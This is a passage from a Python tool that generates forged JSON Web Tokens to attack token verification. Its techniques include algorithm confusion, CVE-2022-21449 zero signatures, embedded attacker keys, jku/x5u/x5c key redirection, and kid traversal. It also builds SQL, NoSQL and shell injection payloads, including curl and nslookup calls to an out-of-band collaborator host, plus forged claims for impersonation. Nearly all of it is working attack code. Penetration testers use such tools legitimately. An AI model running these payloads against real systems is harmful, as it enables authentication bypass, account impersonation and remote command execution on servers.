                      forge(hdr(clean, {"alg": a}), tp, kb, a), kd(kb))
        print(f"[*] alg confusion: {len(cands)} key representations x {len(algs)} alg(s)")
    else:
        skipped.append("alg-confusion: pass --pubkey (from /.well-known/jwks.json, /jwks.json, "
                       "openid-configuration, TLS cert, or derive with: docker run --rm -it portswigger/sig2n <JWT1> <JWT2>)")

    # ---- psychic signatures ---------------------------------------------------------
    for a, n in (("ES256", 32), ("ES384", 48), ("ES512", 66)):
        h = hdr(clean, {"alg": a})
        P.add("psychic-sig", f"{a} r=s=0 raw (CVE-2022-21449, Java 15-18)", f"{seg(h)}.{tps}.{b64u(bytes(2 * n))}")
        P.add("psychic-sig", f"{a} r=s=0 DER (CVE-2022-21449)", f"{seg(h)}.{tps}.MAYCAQACAQA")

    # ---- embedded jwk (symmetric, stdlib) ---------------------------------------------
    oct_jwk = {"kty": "oct", "k": b64u(SQLI_KEY), "kid": ATTACKER_KID}
    P.add("jwk-embed", "HS256 + embedded symmetric jwk (kty=oct)",
          forge(hdr(clean, {"alg": "HS256", "kid": ATTACKER_KID, "jwk": oct_jwk}), tp, SQLI_KEY, "HS256"),
          kd(SQLI_KEY))

    # ---- attacker key material (needs cryptography) --------------------------------
    A = None
    if HAVE_CRYPTO:
        A = load_or_make_attacker(os.path.join(args.outdir, "attacker"), header)
        okid = header.get("kid")
        for kid_label, kid in (("attacker kid", ATTACKER_KID), ("original kid", okid)):
            if kid is None:
                continue
            P.add("jwk-embed", f"RS256 + embedded attacker RSA jwk, {kid_label} (CVE-2018-0114)",
                  forge(hdr(clean, {"alg": "RS256", "kid": kid, "jwk": dict(A["rsa_jwk"], kid=kid)}), tp, A["rsa"]),
                  "attacker RSA")
        P.add("jwk-embed", "ES256 + embedded attacker EC jwk",
              forge(hdr(clean, {"alg": "ES256", "kid": A["ec_jwk"]["kid"], "jwk": A["ec_jwk"]}), tp, A["ec"]),
              "attacker EC")
        P.add("jwk-embed", "RS256 + embedded jwk without kid in header",
              forge(hdr(clean, {"alg": "RS256", "jwk": {k: v for k, v in A["rsa_jwk"].items() if k != "kid"}},
                        drop=("kid",)), tp, A["rsa"]), "attacker RSA")

        trusted = args.trusted
        if not trusted:
            for k in ("jku", "x5u"):
                if isinstance(header.get(k), str):
                    trusted = urlparse(header[k]).netloc
                    break
            if not trusted and isinstance(payload.get("iss"), str) and "://" in payload["iss"]:
                trusted = urlparse(payload["iss"]).netloc

        def jku_tok(url, kid=ATTACKER_KID, field="jku"):
            return forge(hdr(clean, {"alg": "RS256", "kid": kid, field: url}), tp, A["rsa"])

        if args.attacker_url:
            for label, url in url_variants(args.attacker_url, trusted, args.open_redirect):
                P.add("jku", f"{label}: {url}", jku_tok(url), "attacker RSA")
            if okid:
                P.add("jku", "attacker URL with ORIGINAL kid", jku_tok(args.attacker_url, okid), "attacker RSA")
            if isinstance(header.get("jku"), str):
                P.add("jku", "original jku kept, kid swapped to attacker kid", jku_tok(header["jku"]), "attacker RSA")
        else:
            skipped.append("jku/x5u exploit tokens: pass --attacker-url https://YOURHOST/jwks.json "
                           "(and host attacker/jwks.json + cert.pem there)")
        for label, url in ssrf_probes(args.collab, "jku"):
            P.add("jku", label, jku_tok(url), "attacker RSA")

        x5u = args.x5u_url
        if not x5u and args.attacker_url:
            u = urlparse(args.attacker_url)
            x5u = f"{u.scheme}://{u.netloc}{u.path.rsplit('/', 1)[0]}/cert.pem"
        if x5u:
            for label, url in url_variants(x5u, trusted, args.open_redirect)[:4]:
                P.add("x5u", f"{label}: {url}", jku_tok(url, field="x5u"), "attacker RSA")
            if args.attacker_url:
                P.add("x5u", "x5u -> attacker JWKS (some libs expect JWKS at x5u)",
                      jku_tok(args.attacker_url, field="x5u"), "attacker RSA")
        if args.collab:
            P.add("x5u", "SSRF probe -> collaborator", jku_tok(f"http://{args.collab}/x5u", field="x5u"),
                  "attacker RSA")

        P.add("x5c", "RS256 + self-signed attacker cert in x5c",
              forge(hdr(clean, {"alg": "RS256", "kid": ATTACKER_KID, "x5c": A["x5c"]}), tp, A["rsa"]), "attacker RSA")
        P.add("x5c", "RS256 + x5c + x5t#S256 + x5t",
              forge(hdr(clean, {"alg": "RS256", "kid": ATTACKER_KID, "x5c": A["x5c"], "x5t#S256": A["x5t256"],
                                "x5t": A["x5t"]}), tp, A["rsa"]), "attacker RSA")
        if okid:
            P.add("x5c", "RS256 + x5c with ORIGINAL kid",
                  forge(hdr(clean, {"alg": "RS256", "kid": okid, "x5c": A["x5c"]}), tp, A["rsa"]), "attacker RSA")
    else:
        skipped.append("jwk (RSA/EC), jku, x5u, x5c, key-format variants: pip install cryptography")

    # ---- kid ---------------------------------------------------------------------------
    def kid_tok(kid, key):
        return forge(hdr(clean, {"alg": hs_alg, "kid": kid}), tp, key, hs_alg)

    kid_files = [
        (f"{TRAV}/dev/null", [b"", b"\x00"], "/dev/null"),
        ("/dev/null", [b"", b"\x00"], "absolute /dev/null"),
        ("....//....//....//....//....//....//....//....//dev/null", [b"", b"\x00"], "'../' strip-filter bypass"),
        ("..%2f..%2f..%2f..%2f..%2f..%2f..%2f..%2fdev%2fnull", [b""], "URL-encoded traversal"),
        ("..%252f..%252f..%252f..%252f..%252f..%252f..%252fdev%252fnull", [b""], "double URL-encoded"),
        (f"{TRAV}/dev/null\x00", [b""], "null byte to cut an appended extension"),
        (f"{TRAV}/proc/sys/kernel/randomize_va_space", [b"2\n", b"2"], "content '2\\n' (ASLR on)"),
        (f"{TRAV}/proc/sys/kernel/ostype", [b"Linux\n", b"Linux"], "content 'Linux\\n'"),
        (f"{TRAV}/sys/class/net/lo/address", [b"00:00:00:00:00:00\n"], "loopback MAC"),
        ("NUL", [b""], "Windows NUL device"),
        ("..\\..\\..\\..\\..\\..\\..\\NUL", [b""], "Windows NUL via traversal"),
        ("", [b""], "empty kid"),
    ]
    for kid, keys, why in kid_files:
        for k in keys:
            P.add("kid-traversal", f"kid={kid!r} ({why}), {hs_alg}", kid_tok(kid, k), kd(k))
    P.add("kid-traversal", "kid=/etc/passwd probe (watch for error/latency change)",
          kid_tok(f"{TRAV}/etc/passwd", b""), "''")

    for kid in ("x' UNION SELECT 'pwned'-- -", "x' UNION SELECT 'pwned'#", 'x" UNION SELECT "pwned"-- -',
                "x') UNION SELECT 'pwned'-- -", "0 UNION SELECT 'pwned'", "x' UNION SELECT 'pwned' FROM dual-- -",
                "x' UNION ALL SELECT 'pwned','pwned'-- -", "x' UNION SELECT 'pwned','pwned','pwned'-- -"):
        P.add("kid-sqli", f"kid={kid!r} -> server key becomes 'pwned'", kid_tok(kid, SQLI_KEY), kd(SQLI_KEY))
    P.add("kid-sqli", "kid UNION selects base64('pwned') (key stored base64)",
          kid_tok("x' UNION SELECT 'cHduZWQ='-- -", SQLI_KEY), kd(SQLI_KEY))
    for kid in ("'", "\"", "x' OR '1'='1", "x' AND SLEEP(5)-- -", "x' AND 1=(SELECT 1 FROM PG_SLEEP(5))-- -",
                "x'; WAITFOR DELAY '0:0:5'-- -", "x' AND 1=DBMS_PIPE.RECEIVE_MESSAGE('a',5)-- -"):
        P.add("kid-sqli", f"detection kid={kid!r} (error / 5 s delay)", kid_tok(kid, SQLI_KEY), kd(SQLI_KEY))
    for kid in ({"$ne": None}, {"$gt": ""}, ["x", "y"], 1, True):
        P.add("kid-nosqli", f"kid={jdump(kid)} (type confusion / NoSQL operator)", kid_tok(kid, SQLI_KEY), kd(SQLI_KEY))

    cmdi = ["x;sleep 10;", "x|sleep 10", "x$(sleep 10)", "x`sleep 10`", "|sleep 10", "x&ping -n 11 127.0.0.1&",
            "x||sleep 10||"]
    if args.collab:
        c = args.collab
        cmdi += [f"x;nslookup {c};", f"x|nslookup {c}", f"x$(nslookup {c})", f"x`nslookup {c}`",
                 f"|nslookup {c}", f"x&nslookup {c}&", f"x;curl http://{c}/kid;"]
        P.add("kid-ssrf", "kid as URL -> collaborator", kid_tok(f"http://{c}/kid", SQLI_KEY), kd(SQLI_KEY))
    else:
        skipped.append("kid OAST payloads (cmdi/SSRF out-of-band): pass --collab xyz.oastify.com")
    for kid in cmdi:
        P.add("kid-cmdi", f"kid={kid!r} (Ruby open('|..'), shell-outs)", kid_tok(kid, SQLI_KEY), kd(SQLI_KEY))

    # ---- claim variants ---------------------------------------------------------------
    method = args.forge
    if method == "auto":
        method = "secret" if known_secret is not None else None
    if method is None:
        skipped.append("claim variants (exp/aud/iss/role/id/parser tricks): re-run with --forge <method that "
                       "worked> (keep-sig | strip-sig | none | secret | jwk | jku)")
    base = copy.deepcopy(payload)
    if isinstance(base.get("exp"), (int, float)) and method != "keep-sig":
        base["exp"] = int(time.time()) + 10 * 365 * 86400
    fh = hdr(header, extra_hdr)

    if method == "keep-sig":
        sign, note = (lambda pl: f"{h64}.{seg(pl)}.{s64}"), "orig sig (only if sig unchecked)"
    elif method == "strip-sig":
        sign, note = (lambda pl: f"{h64}.{seg(pl)}."), "stripped"
    elif method == "none":
        sign, note = (lambda pl: forge(hdr(fh, {"alg": args.none_alg}), pl)), f"alg={args.none_alg}"
    elif method == "secret":
        if known_secret is None:
            sys.exit("[-] --forge secret needs --secret / --secret-file or a cracked secret")
        sign, note = (lambda pl: forge(hdr(fh, {"alg": hs_alg}), pl, known_secret, hs_alg)), kd(known_secret)
    elif method in ("jwk", "jku"):
        if A is None:
            sys.exit("[-] --forge jwk/jku needs the cryptography package")
        if method == "jwk":
            sign = lambda pl: forge(hdr(fh, {"alg": "RS256", "kid": ATTACKER_KID, "jwk": A["rsa_jwk"]},
                                        drop=KEY_HEADERS), pl, A["rsa"])
        else:
            if not args.attacker_url:
                sys.exit("[-] --forge jku needs --attacker-url")
            sign = lambda pl: forge(hdr(fh, {"alg": "RS256", "kid": ATTACKER_KID, "jku": args.attacker_url},
                                        drop=KEY_HEADERS), pl, A["rsa"])
        note = "attacker RSA"
    if method is not None:
        print(f"[*] claim variants signed with: {method}")
        for desc, pl in claim_variants(base, overrides, args.impersonate):
            P.add("claims", f"[{method}] {desc}", sign(pl), note)

    # ---- serialization / parser tricks ---------------------------------------------------
    pad = lambda x: x + "=" * (-len(x) % 4)
    P.add("format", "'=' padding on every segment (original token)", f"{pad(h64)}.{pad(p64)}.{pad(s64)}")
    std = s64.replace("-", "+").replace("_", "/")
    if std != s64:
        P.add("format", "signature in standard base64 (+/)", f"{h64}.{p64}.{std}")
    P.add("format", "extra 4th segment", f"{h64}.{p64}.{s64}.AAAA")
    P.add("format", "JWS JSON flattened serialization (original)",
          jdump({"protected": h64, "payload": p64, "signature": s64}))
    P.add("format", "JWS JSON flattened, alg none, tampered claims",
          jdump({"protected": seg(hdr(clean, {"alg": "none"})), "payload": tps, "signature": ""}))
    P.add("format", "CVE-2022-39227 python-jwt JSON/compact polyglot (tampered claims)",
          '{"  ' + h64 + "." + tps + '.":"","protected":"' + h64 + '", "payload":"' + p64
          + '","signature":"' + s64 + '"}')
    P.add("format", "nested: cty=JWT, alg none wrapping tampered unsigned token",
          forge({"alg": "none", "cty": "JWT"}, f"{seg(hdr(clean, {'alg': 'none'}))}.{tps}."))
    P.add("format", "nested: cty=JWT, alg none wrapping the ORIGINAL signed token",
          forge({"alg": "none", "cty": "JWT"}, token))

    # ---- output ------------------------------------------------------------------------
    items = P.items
    if args.only:
        pref = [x.strip() for x in args.only.split(",") if x.strip()]
        items = [i for i in items if any(i["category"].startswith(p) for p in pref)]
        for n, i in enumerate(items, 1):
            i["id"] = n
    with open(os.path.join(args.outdir, "payloads.txt"), "w", newline="\n") as f:
        f.write("\n".join(i["token"] for i in items) + "\n")
    with open(os.path.join(args.outdir, "payloads.json"), "w") as f:
        json.dump(items, f, indent=2)

    if not args.quiet:
        w = max(len(i["category"]) for i in items)
        print()
        for i in items:
            t = i["test"] if len(i["test"]) <= 90 else i["test"][:87] + "..."
            print(f"{i['id']:>4}  {i['category']:<{w}}  {t:<90}  key={i['signing_key']}")
    counts = {}
    for i in items:
        counts[i["category"]] = counts.get(i["category"], 0) + 1
    print("\n[*] " + ", ".join(f"{k}:{v}" for k, v in counts.items()))
    print(f"[*] {len(items)} payloads -> {os.path.join(args.outdir, 'payloads.txt')} (+ payloads.json)")
    if A is not None:
        print(f"[*] attacker material -> {os.path.join(args.outdir, 'attacker')} (jwks.json, cert.pem)")
    for s in skipped:
        print("[skip]", s)


if __name__ == "__main__":
    main()
